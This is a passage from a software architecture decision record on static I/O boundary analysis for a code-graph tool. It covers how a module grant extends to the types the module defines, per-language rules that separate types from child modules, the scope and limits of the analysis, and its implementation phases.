- **Why the rule has this shape.** A grant is a dated audit. Its author read one module's source and either rowed every I/O-performing name or found none. The types that module defines live in that same source, so the audit covered their methods. A child module is a different source file with its own surface, so the audit says nothing about it. The three counterexamples that made `module_io_is_enumerated` match exactly (`urllib` against `urllib.request`, Go `os` against `os/exec`, Rust `::` paths) are all child modules, and all three still bind. What changed is the slot: a typed resolver labels a method call by the receiver's defining type ([ADR-0051](0051-module-key-axis.md) §2, a type is an owner path), so `io.TextIOWrapper`, `builtins.dict` and `numpy.ndarray` arrive where the tree-sitter arm said `io`, nothing, or `numpy`. On the self tree a scip-python map produced 86 such slots and every one withheld every verdict ([measurement 0031](../measurements/0031-self-claims-scip-python-receiver-denominator.md)). Granting them one at a time, as `rust.yaml` does today with `std::collections::HashMap` beside `std::collections`, records no examination the module grant did not already record, and the list grows with whichever resolver is switched on.
- **The one question the gate asks.** For a slot `P<sep>N` that no grant names exactly: is `P` granted, and is `N` a type defined at `P` rather than a child module? Yes to both passes the slot. Anything else keeps the exact rule. A wrong "type" answer manufactures a false all-clear, so the answer is never guessed from spelling where the spelling does not settle it.
- **Who answers "type, not child module", per language, in this order, from facts the tool already holds.** (1) The producer of the slot, when it knows: a typed resolver (scip-python, rust-analyzer) reports the symbol's kind, and a tree-sitter arm that typed the receiver knows the slot *is* the receiver's type; the analyzer stamps the kind on the edge, and an absent stamp means unknown. (2) The language's own spelling, where it separates the two: Go joins a child package with `/` and a member with `.`, so `os.File` is a member and `os/exec` is a package. (3) The language's module enumeration, where the catalogue has one: Python's standard-library list says `io.TextIOWrapper` is not a module and `os.path` is, and a language that gains a stdlib list gains this answer with it. (4) Otherwise no inference: the slot must be granted or rowed exactly, as today. Python has no spelling rule at all (`datetime.timezone` is a class, `os.path` a module, both lowercase), which is why (1) and (3) exist; Go needs only (2); Rust and Java reach (1) with a typed backend and (4) without one.
- **What "complete" now covers, and the one-time cost.** Complete means the module's functions *and* the methods of the types it defines. Every existing grant is re-read once against that bar; one whose author did not read the types is re-dated after they do, or narrowed. A type that performs I/O gets rows at the type key (`io.TextIOWrapper` `write`, as `os.File` `Write` and `std::fs::File` `read` already have), because a grant on its module would otherwise turn its unrowed I/O into an examined negative. Per-type grants under a granted parent (`rust.yaml`'s `HashMap`, `HashSet`, `BTreeSet`, `Arc`, `Mutex`) become redundant and may be pruned; those under an ungranted parent (`std::collections::hash_map::Entry`, `std::io::ErrorKind`) stay, because the rule does not reach them.
- **Pre-registered for the implementation.** On the self tree the scip-python map must reach the tree-sitter map's verdicts with the same evidence. Any call the tree-sitter map classified as I/O that the scip map passes on a grant is a defect in the rows, not a success of the rule. No per-type grant is added to clear a slot the rule should clear.
- **As built (2026-12-14).** "Re-dated after they do" is a line on the grant row, `types_read: <date>`: a grant passes a type slot only when it carries one (`IoBoundaryCatalog.module_types_read`), so a grant not yet re-read keeps vouching for its own name alone and the re-read can go grant by grant. Oracle (1) is the edge meta key `slot_type_owner`, the owner path the slot's type is defined at; scip-python writes it when the slot's descriptors are namespaces then types, and a stamp that does not prefix the slot, or sits beside a disjunctive slot, is ignored. Oracle (2) reads Go: `P.N` with no `/` in `N` and `N` exported. Not built yet: a stamp from the tree-sitter Python arm, and oracle (3), since `python.yaml`'s `stdlib_modules` lists top-level modules only. `module_io_is_enumerated` stays the one reader of the grants; `vouching_grant` names the grant that passed a slot, which is what `load_bearing_grants` reports.
- **An interface is not a type slot (owner ruling 2026-12-15).** A type-aware producer labels a call by the class whose stub DECLARES the callee. When that class is an interface (`typing.Mapping` for `os.environ.get`, `typing.IO` for `sys.stderr.write`, `io.TextIOBase` for a file's `write`) the label names what the receiver satisfies, not the receiver, and the method that runs is in a class the label does not name. Such a call is an **abstention about the receiver's module**: the producer states no module for it (ADR-0057 §15), keeps the interface in the edge's `interface_declarer` meta, and the call is an untyped receiver, disclosed under that caveat, unless the syntax arm named the receiver at the same site (§15 then folds the two). So no grant and no row is ever placed at an interface, and a grant with `types_read` on a module that defines both (`io`) vouches for its concrete types only. The set is `hypergumbo_core.interface_declarers`: every class of `typing`, `typing_extensions` and `collections.abc`, and the abstract bases of `io`.

**Runtime I/O.** Decision: **include but tag as `runtime_io`.** Python's import system reads `.py`/`.pyc` files — this is real I/O but universal. Tag it distinctly so it can be filtered from reports that focus on application-level I/O.

**Dynamic dispatch.** Decision: **flag as unresolvable.** When a call target is computed at runtime (`getattr(obj, name)()`), the I/O boundary status is unknown. Flag the call site with `io_boundary: "unknown_dynamic"` so the boundary map is explicit about what it cannot determine.

**Naming.** Decision: **"I/O boundary analysis"** for the feature, **"boundary map"** for the output artifact, **"claim verification"** for the security layer. These are descriptive and unambiguous.

### 8. Scope and limitations

**What this can do:**
- Exhaustively enumerate I/O boundary calls in pure managed-language code
- Trace call chains from application entry points to I/O primitives
- Flag opaque native code boundaries
- Cross FFI boundaries when source + linker are available
- Integrate with crypto-flow tracing to distinguish encrypted vs. plaintext I/O
- Verify stated security claims against the actual code graph

**What this cannot do:**
- See inside compiled native code without source (strace/dtrace needed for runtime verification)
- Determine conditions under which an I/O path executes (requires control-flow sensitivity beyond the current graph)
- Guarantee that analyzed source matches the binary actually running (reproducible builds problem)
- Detect I/O performed by the language runtime itself (import machinery, GC finalizers, etc.) — tagged as `runtime_io` but not exhaustively enumerable
- Replace a full security audit — this is evidence gathering, not a proof system

**Future work that would strengthen the analysis:**
- Control-flow sensitivity: "this `fs_write` only executes when `--output-file` is passed"
- Data classification propagation: track whether data flowing to an I/O boundary is "user content," "metadata," or "ciphertext"
- Runtime correlation: compare static boundary map against strace/dtrace output to find divergences
- Supply-chain depth integration: distinguish "my code does `net_send`" from "my dependency's dependency does `net_send`"

## Consequences

### Positive

1. **Enables informed trust decisions**: users can see exactly what a program does to their machine before running it outside a sandbox
2. **Security claims become testable**: project maintainers can write claims and CI can verify them on every commit
3. **Builds on existing infrastructure**: no new graph model needed — this is a composition of existing edge metadata, YAML catalogs, and slice traversal
4. **Polyglot by design**: works across hypergumbo's full language coverage, which matters for projects like PlazaFlow (Rust + TypeScript + C)
5. **Honest about limitations**: the transparency tier model makes it clear what the analysis can and cannot see

### Negative

1. **I/O primitive catalogs require curation**: each language needs a manually maintained list of stdlib I/O functions. This is finite and stable work, but it is work.
2. **Opaque boundaries reduce confidence**: for projects heavy on native code (ML/data science Python, game engines), many paths will be flagged as opaque rather than fully traced
3. **No control-flow sensitivity**: "this code *can* reach `fs_write`" is weaker than "this code *will* reach `fs_write` under conditions X." Users must understand this limitation.
4. **Security claim YAML format needs iteration**: the constraint language for expressing claims will need real-world usage to converge

### Neutral

- Does not conflict with existing dataflow analysis — the two systems share infrastructure but answer different questions
- The I/O primitive catalogs could eventually be community-maintained (similar to security advisory databases)

## Implementation phases

### Phase 1: Python I/O boundary map (dogfood on hypergumbo itself)

1. Write `io_primitives/python.yaml` catalog
2. Add boundary-tagging pass in analysis pipeline
3. Add `hypergumbo io-boundaries` CLI command
4. Run on hypergumbo's own codebase and verify results manually
5. Publish boundary map as documentation

This is the minimum useful increment: hypergumbo analyzing itself, answering the original trust question.

### Phase 2: Multi-language catalogs and FFI tracing

1. Add catalogs for Rust, JavaScript/TypeScript, C, Go, Java
2. Integrate with FFI linkers so chains cross language boundaries
3. Test on a polyglot project (PlazaFlow is the natural candidate)

### Phase 3: Security claim verification

1. Design the claim YAML format based on real claims from real projects
2. Implement the verifier
3. Add `hypergumbo verify-claims` CLI command
4. Integrate with crypto-flow linker for encrypted-vs-plaintext reasoning

### Phase 4: CI integration and ecosystem

1. GitHub Action / CI step that runs claim verification on every PR
2. Standard claim templates for common security properties
3. Community-maintained I/O primitive catalogs for additional languages

## Relationship to other ADRs

- **ADR-0015 (Dataflow Access Modes)**: provides the edge metadata model and YAML pattern infrastructure reused here
- **ADR-0012 (Pass Unification)**: I/O boundary tagging is a post-processing pass, fitting the existing multi-pass architecture
- **ADR-0008 (Autonomous Governance)**: security claim verification could extend the structural fix protocol — a violated security claim is an invariant violation
